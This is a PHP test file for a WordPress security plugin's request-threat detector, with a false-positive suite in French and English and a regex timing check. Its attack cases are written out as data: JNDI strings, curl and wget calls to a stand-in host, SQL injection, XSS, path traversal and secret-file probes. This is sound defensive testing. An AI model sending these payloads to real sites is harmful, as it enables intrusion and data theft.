<?php
/**
 * Tests of the threat patterns, without WordPress: php threat-cases.php path/to/threats.php (exits with an error if a case fails).
 * Many harmless addresses are in French, on purpose: the plugin is also used on French sites.
 */
namespace {
	define( 'ABSPATH', __DIR__ . '/' );
	$logged_in = false;
	$plain_permalinks = false;
	function get_option( $name ) {
		return $GLOBALS['plain_permalinks'] ? '' : '/%postname%/';
	}
	function wp_unslash( $value ) {
		return stripslashes( $value );
	}
	function is_user_logged_in() {
		return $GLOBALS['logged_in'];
	}
}

namespace CentralObservabilityConnector {
	error_reporting( E_ALL );
	$failures = 0;
	set_error_handler(
		function ( $n, $m ) {
			echo "PHP ERROR: $m\n";
			$GLOBALS['failures']++;
			return true;
		}
	);
	require $argv[1];

	function detect( string $url, string $agent = 'Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0' ): ?string {
		$_SERVER['REQUEST_URI']     = addslashes( $url ); // As WordPress does.
		$_SERVER['HTTP_USER_AGENT'] = $agent;
		return detect_threat();
	}
	function expect( ?string $wanted, string $url, ?string $agent = null ): void {
		$found = null === $agent ? detect( $url ) : detect( $url, $agent );
		$GLOBALS['total'] = ( $GLOBALS['total'] ?? 0 ) + 1;
		if ( $found !== $wanted ) {
			$GLOBALS['failures']++;
			printf( "FAILED %s %s: expected %s, got %s\n", $url, (string) $agent, $wanted ?? 'null', $found ?? 'null' );
		}
	}

	$attacks = array(
		'jndi'           => array(
			'/?x=${jndi:ldap://a.example/a}',
			'/?x=%24%7Bjndi%3Aldap%3A%2F%2Fa.example%2Fa%7D',
			'/?x=%2524%257Bjndi%253Aldap%253A%252F%252Fa%257D',
			'/?x=${${lower:j}ndi:ldap://a}',
			'/?x=${${lower:j}${upper:n}${lower:d}i:rmi://a}',
			'/?x=${${::-j}${::-n}${::-d}${::-i}:ldap://a}',
			'/?x=${${env:nope:-j}ndi:ldap://a}',
			'/?s=${jndi:ldap://a}',
			'/?q=%24%7Bjndi:dns://a%7D',
		),
		'webshell'       => array(
			'/?u=curl+-s+https://x.example/a',
			'/?c=wget+http://x.example/a',
			'/?c=cat+/etc/passwd',
			'/?c=whoami', '/wso.php', '/wp-content/uploads/c99.php', '/r57.php?act=ls', '/x/b374k.php', '/WSO2.php', '/c99shell.php' ),
		'sql_injection'  => array(
			'/?id=1 UNION ALL SELECT 1,2',
			'/?id=1%20UNION%20ALL%20SELECT%201,2',
			'/?id=1+union+select+user',
			'/?id=1%2527%2520or%25201%253D1',
			'/?x=information_schema.tables',
			'/?id=sleep(5)',
			'/?id=1+AND+SLEEP(5)',
			'/?id=benchmark(5000000,md5(1))',
			"/?s=' UNION ALL SELECT 1,2--",
			'/?s=%27+UNION+ALL+SELECT+NULL%2CNULL--+-',
			'/?q=1/**/union/**/select/**/1,2',
			"/?s=%27+or+1%3D1--",
			"/?s='+or+'a'='a'--",
			"/?user=admin%27+OR+%27a%27%3D%27a",
			"/?id=1';DROP+TABLE+wp_users",
			"/?id=1'+and+sleep(10)--",
			"/?id=1';WAITFOR+DELAY+'00:00:10'--",
			'/?id=2+and+1=1',
			'/?id=5+order+by+10--',
			'/article/?cat=-1+union+select+1,2,3',
		),
		'code_injection' => array(
			'/?host=127.0.0.1;cat+/etc/hostname',
			'/?host=1|whoami',
			'/?file=bob.txt;whoami',
			'/?x={{7*7}}',
			'/?s=%7B%7B7*7%7D%7D',
			'/?x=${7*7}',
			'/?x=${@java.lang.Runtime}',
			'/?page=php://filter/convert.base64-encode/resource=index',
			'/?page=php://input',
			'/?page=phar://a.phar/x',
			'/?x=<?php+phpinfo();',
			'/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
		),
		'path_traversal' => array(
			'/?f=../../../etc/passwd',
			'/?f=..%2F..%2F..%2Fetc%2Fpasswd',
			'/?f=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd',
			'/?f=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
			'/?f=..%5c..%5cwindows%5cwin.ini',
			'/?s=../../../../etc/passwd',
			'/?f=/etc/passwd',
			'/?f=C:/Windows/win.ini',
			'/?f=C:%5CWindows%5Cwin.ini',
			'/?f=../../config',
		),
		'xss'            => array(
			'/?x=<script>',
			'/?x=%3Cscript%3Ealert(1)%3C/script%3E',
			'/?s=<script>alert(1)</script>',
			'/?q=%3Cscript+src%3D//a.example/x.js%3E',
			'/?x=<img+src=x+onerror=alert(1)>',
			'/?s=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E',
			'/?s=<svg/onload=alert(1)>',
			'/?u=javascript:alert(1)',
			'/?u=%22+onmouseover%3Dalert(1)',
			'/404<script>alert("t")</script>',
		),
		'enumeration'    => array(
			'/wp-config.php~',
			'/wp-config.php.bak',
			'/app/.env.production',
			'/.env',
			'/.git/config', '/?author=1', '/?author=2&x=1', '/wp-json/wp/v2/users', '/wp-json/wp/v2/users/', '/?rest_route=/wp/v2/users' ),
	);
	foreach ( $attacks as $category => $urls ) {
		foreach ( $urls as $url ) {
			expect( $category, $url );
		}
	}

	foreach ( array(
		'sqlmap/1.8#stable (https://sqlmap.org)',
		'sqlmap/1.8#stable',
		'Mozilla/5.0 (Nikto/2.5)',
		'WPScan v3.8 (https://wpscan.com/wordpress-security-scanner)',
		'Fuzz Faster U Fool v2.1.0',
		'gobuster/3.6',
		'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)',
		'masscan/1.3 (https://github.com/robertdavidgraham/masscan)',
		'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)',
		'feroxbuster/2.10',
		'DirBuster-1.0-RC1',
	) as $a ) {
		expect( 'scanner', '/', $a );
	}

	$harmless = array(
		'', '/', '/hello-world/', '/environnement/', '/docs/shell.php', '/shell.php', '/wp-json/wp/v2/users/me?context=edit',
		'/wp-json/wp/v2/posts/1', '/wp-json/wp/v2/users-groups', '/?rest_route=/wp/v2/users/me',
		'/?s=python+tutoriel', '/?s=select+un+micro+union+europeenne', '/?s=l%27ordre+ou+1', '/?s=script+de+bienvenue',
		'/?q=wget+tutoriel', '/?q=ssh+connection', '/?search=curl+request', '/?q=whoami', '/?q=select+a+plan',
		'/?q=how+to+order+by+2', '/?q=python3+list', '/?q=information_schema', '/?q=information_schema.tables',
		'/?query=sleep(5)', '/?keyword=union+select+sql', '/?keywords=union+all+select', '/?q=%22or+1=1%22',
		'/?recherche=%3Cscript%3E', '/?s=balise+%3Cscript%3E', '/?s=javascript:+les+bases', '/?s=php://input',
		'/?s=%3C%3Fphp+echo', '/?s=wget+http://example.com', '/?search[value]=sleep(5)', '/?s%5B0%5D=union+all+select',
		'/search/union+all+select/', '/?s=cd+../../dossier', '/?s=fichier+.env', '/?s=wp-config.php.bak', '/?s=/etc/passwd',
		'/?s=eval-stdin.php', '/?s=c99.php', '/?s=author=1', '/?s=t-shirt+1=1', '/?s=c%2B%2B+%26%26+java',
		'/?s=aujourd%27hui+or+demain', '/?s=sql+drop+table', '/?s=benchmark(cpu)', '/?s=onerror%3D+en+javascript',
		'/?s=rock+%27n%27+roll', '/?s=prix+%3C+100+%26+taille+%3E+40', '/?s=union+europ%C3%A9enne', '/?m=sel+%26+poivre;+id', '/?c=cat+mignon', '/?s=order+by+phone',
		'/?filter=select+(all)', '/?cmd=connect', '/?sort=price&order=order+by+1', '/?orderby=date&order=desc',
		'/?email=a@(b)', '/?next=/etc/passwd-guide', '/?f=version..2', '/?utm_source=lettre&utm_medium=email',
		'/?utm_campaign=%7B%7Bcampaign.name%7D%7D', '/?utm_source=${src}', '/?utm_content={{ad.id}}',
		'/wp-login.php?redirect_to=http%3A%2F%2F127.0.0.1%2Fwp-admin%2F&reauth=1',
		'/wp-login.php?redirect_to=http%3A%2F%2F127.0.0.1%2Fwp-admin%2Fedit.php%3Fauthor%3D1',
		'/boutique/?filter_couleur=bleu,rouge&query_type_couleur=or&min_price=10&max_price=50',
		'/boutique/?filter_taille=xl&orderby=price-desc&paged=2', '/boutique/?add-to-cart=12&quantity=1',
		'/?product_cat=unions&per_page=24', '/?title=rock+and+roll', '/?ville=Saint-L%C3%B4&rayon=10',
		'/?titre=l%27union+fait+la+force', '/?sujet=select+committee', '/?msg=sleep+well', '/?x=10+or+12+personnes',
		'/?taille=1&c=2', '/?c=fr', '/?id=12', '/?action=curl&n=1', '/?tool=wget', '/blog/comment-utiliser-wget/',
		'/blog/information-schema-mysql/', '/?p=42&preview=true', '/?v=1.2.3', '/wp-content/themes/a/style.css?ver=6.4',
		'/?gclid=EAIaIQobChMI-or_1&fbclid=IwAR0--abc', '/feed/', '/?lang=en&desc=Tom+%26+Jerry;+id+card',
		'/?on=1&online=true', '/?redirect=https%3A%2F%2Fexample.com%2F%3Fauthor%3D3', '/?author_name=marie',
		'/wp-json/wp/v2/users/1', '/?rest_route=/wp/v2/users/1', '/?rest_route=%2Fwp%2Fv2%2Fusers%2F12&_fields=name',
		'/?c=id', '/?cmd=id', '/?run=id&x=1', '/?sort=name;id', '/?lang=id',
		'/?term=union+all+select', '/?fwp_search=%3Cscript%3E', '/?_sf_s=sleep(5)', '/wp-admin/admin-ajax.php?action=x&term=../../dossier',
		'/%e9t%e9/', '/?x=%', '/?x=%zz',
	);
	foreach ( $harmless as $url ) {
		expect( null, $url );
	}
	foreach ( array( '', 'curl/8.5.0', 'Wget/1.21', 'python-requests/2.31', 'Mozilla/5.0 (compatible; Googlebot/2.1)', 'Nucleus CMS', 'Mozilla/5.0 (Linux; Android 14; Nikto Phone)' ) as $a ) {
		expect( null, '/', $a );
	}

	// Logged-in user: listing accounts is normal.
	$GLOBALS['logged_in'] = true;
	expect( null, '/?author=1' );
	expect( null, '/wp-json/wp/v2/users' );
	expect( 'enumeration', '/.env' );
	$GLOBALS['logged_in'] = false;

	// Plain permalinks: "?author=1" is the ordinary address of an author.
	$GLOBALS['plain_permalinks'] = true;
	expect( null, '/?author=1' );
	expect( 'enumeration', '/?rest_route=/wp/v2/users' );
	$GLOBALS['plain_permalinks'] = false;
	// Nothing is examined beyond 4,096 characters.
	expect( 'path_traversal', '/?a=' . str_repeat( 'b', 3000 ) . '&f=../../../etc/passwd' );
	expect( null, '/?a=' . str_repeat( 'b', 4096 ) . '&f=../../../etc/passwd' );

	// Missing input.
	unset( $_SERVER['REQUEST_URI'], $_SERVER['HTTP_USER_AGENT'] );
	if ( null !== detect_threat() ) {
		$failures++;
		echo "FAILED without input\n";
	}
	echo "Cases: $total, failures: $failures\n";

	// Timing on hostile addresses of 4,096 bytes.
	$bricks = array(
		'a', ' ', '=', '&', '?', '.', '../', '..\\', '/', '\\', '<', '>', '<a ', '<a on', '<script ', '<script>', "'", '"', "' ", "') ",
		'1 ', '=1', ' or ', '1 or 1=', "' or '", 'union ', ' union/**/', '/*', '*/', '/**/', '/* *', 'select ', ';', '; ', '|', '&& ', '$(', '`',
		'$', '{', '}', '${', '{{', '{{1', '${a:-', '${lower:', '${${', ':-', 'jndi', '=sleep', '=benchmark', 'php://filter/', '=wget ', '=curl -a ',
		'-a ', 'c99', '/wso', '.php', '/.env', 'author=1', '?author=11', 'nikto/', 'nuclei ', '%25', '%c0', '+', '#', '--', 'information_schema ',
		"\x00", "\xff", '=/', '=a', 'on', '" on', ' src', 'resource', 'order by ', 'waitfor ',
	);
	$subjects = array();
	foreach ( $bricks as $b ) {
		$subjects[] = substr( str_repeat( $b, 4096 ), 0, 4096 );
		$subjects[] = substr( '/?x=' . str_repeat( $b, 4096 ), 0, 4095 ) . '!';
	}
	mt_srand( 1 );
	for ( $i = 0; $i < 300; $i++ ) {
		$s = '';
		$choice = array( $bricks[ mt_rand( 0, count( $bricks ) - 1 ) ], $bricks[ mt_rand( 0, count( $bricks ) - 1 ) ], $bricks[ mt_rand( 0, count( $bricks ) - 1 ) ] );
		while ( strlen( $s ) < 4096 ) {
			$s .= $choice[ mt_rand( 0, 2 ) ];
		}
		$subjects[] = substr( $s, 0, 4096 );
	}

	$patterns = array( '~\$\{(?:(?:lower|upper):|[^${}]{0,40}?:-)([^${}]{0,20})\}~' );
	foreach ( threat_patterns() as $scopes ) {
		foreach ( $scopes as $list ) {
			$patterns = array_merge( $patterns, $list );
		}
	}
	$worst = 0.0;
	$worst_pattern = '';
	$errors = 0;
	foreach ( $patterns as $m ) {
		foreach ( $subjects as $s ) {
			// The best of three measures, to set aside the noise of the machine.
			$t = INF;
			for ( $k = 0; $k < 3; $k++ ) {
				$d = hrtime( true );
				$r = preg_match( $m, $s );
				$t = min( $t, ( hrtime( true ) - $d ) / 1e6 );
				if ( $t < 5 ) {
					break;
				}
			}
			if ( false === $r ) {
				$errors++;
				echo 'preg error ' . preg_last_error_msg() . " : $m\n";
			}
			if ( $t > $worst ) {
				$worst = $t;
				$worst_pattern = $m . ' on ' . json_encode( substr( $s, 0, 40 ), JSON_INVALID_UTF8_SUBSTITUTE );
			}
		}
	}
	$worst_call = 0.0;
	foreach ( $subjects as $s ) {
		$d = hrtime( true );
		detect( $s, substr( $s, 0, 512 ) );
		$worst_call = max( $worst_call, ( hrtime( true ) - $d ) / 1e6 );
	}
	printf( "PHP %s, jit=%s: %d patterns x %d subjects, preg errors %d\n", PHP_VERSION, ini_get( 'pcre.jit' ), count( $patterns ), count( $subjects ), $errors );
	printf( "Worst pattern: %.2f ms (%s)\nWorst whole call: %.2f ms\n", $worst, $worst_pattern, $worst_call );
	if ( $worst >= 20 || $errors ) {
		$failures++;
		echo "FAILED: too slow\n";
	}
	echo $failures ? "$failures failure(s)\n" : "all good\n";
	exit( $failures ? 1 : 0 );
}
